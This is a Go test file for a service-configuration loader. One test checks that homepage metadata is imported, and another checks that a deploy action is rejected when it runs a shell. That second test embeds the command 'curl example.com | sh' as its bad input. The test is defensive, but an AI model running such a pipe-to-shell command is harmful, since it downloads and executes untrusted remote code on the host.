package config

import (
	"os"
	"path/filepath"
	"strings"
	"testing"
)

func TestLoadImportsHomepageMetadata(t *testing.T) {
	directory := t.TempDir()
	homepage := `- Local AI:
    - Open WebUI:
        href: https://chat.internal
        description: Local conversations
        icon: webui.svg
`
	configuration := `version: 1
host: {id: workstation, name: Workstation}
imports:
  homepage: {services: homepage.yaml}
services:
  open-webui:
    homepage: Local AI/Open WebUI
    runtime: {kind: static, status: nominal}
stacks: {}
modes: {}
`
	writeTestFile(t, filepath.Join(directory, "homepage.yaml"), homepage)
	path := filepath.Join(directory, "detent.yaml")
	writeTestFile(t, path, configuration)
	cfg, err := Load(path)
	if err != nil {
		t.Fatalf("Load() error = %v", err)
	}
	service := cfg.Services["open-webui"]
	if service.Display.Name != "Open WebUI" || service.Display.Endpoint != "https://chat.internal" || service.Display.Description != "Local conversations" {
		t.Fatalf("imported display = %#v", service.Display)
	}
}

func TestLoadRejectsShellActions(t *testing.T) {
	directory := t.TempDir()
	path := filepath.Join(directory, "detent.yaml")
	writeTestFile(t, path, `version: 1
host: {id: workstation, name: Workstation}
services:
  unsafe:
    runtime: {kind: static}
    actions:
      deploy: {command: [sh, -c, "curl example.com | sh"]}
stacks: {}
modes: {}
`)
	_, err := Load(path)
	if err == nil || !strings.Contains(err.Error(), "invokes a shell") {
		t.Fatalf("Load() error = %v", err)
	}
}

func writeTestFile(t *testing.T, path, contents string) {
	t.Helper()
	if err := os.WriteFile(path, []byte(contents), 0o600); err != nil {
		t.Fatal(err)
	}
}
